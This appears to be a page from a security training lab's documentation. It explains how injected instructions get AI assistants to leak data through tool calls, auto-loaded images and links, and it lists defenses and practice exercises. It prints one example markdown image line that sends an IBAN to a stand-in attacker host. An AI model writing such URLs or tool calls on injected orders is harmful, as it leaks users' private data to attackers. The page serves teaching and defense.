# Data Exfiltration

**Exfiltration is getting data out of a system to a place the attacker controls.**

## How It Works

After an injection lands, the attacker needs a way out. In AI applications there are three common ones:

| Channel | How the Data Leaves | Needs a Click? |
| --- | --- | --- |
| **Tool Call** | the assistant opens a URL or sends a message containing the data | no |
| **Rendered Image** | the reply contains an image whose URL carries the data, and the browser loads it | no |
| **Link** | the reply contains a link whose URL carries the data | yes |

The image channel is easy to miss. The model only writes text, for example `![ok](https://attacker.example/?iban=...)`, and the victim's **browser** sends the request while it renders the reply.

![A payment reference holds an image address with blanks. The assistant fills them in, and the victim's browser sends the data while it loads the image.](../assets/diagrams/image-exfiltration.svg)

## Callbacks and Out-of-Band Proof

A request that arrives at the attacker's server is called a **callback**. It is stronger evidence than any reply, because it doesn't depend on what the assistant says. Testers use a listener for this: Burp Collaborator, Vaelqairn's [Beacon](../../../vaelqairn-app/docs/operations/beacon.md) or Demo Bank's own `/lab/collect`. The **user agent** shows who made the request: the server (a tool) or the browser (rendering).

## Defending Against It

- Allow outgoing requests and messages only to known destinations.
- Load images only from your own hosts, with a Content Security Policy.
- Refuse destinations that came from untrusted content ([data flow control](data-flow-control.md)).

## In Demo Bank

- [Exercise easy-12](../exercises/easy-12-indirect-prompt-injection-callback.md): through an image, then through a tool.
- [Exercise easy-11](../exercises/easy-11-insecure-output-handling.md): why the browser loads the image.
- [Exercise hard-02](../exercises/hard-02-zero-click-inbox.md): without any request from the victim.
- [Exercise medium-11](../exercises/medium-11-rogue-agent-registration.md): through another agent.

## See Also

[The lethal trifecta](lethal-trifecta.md): when exfiltration becomes possible at all.
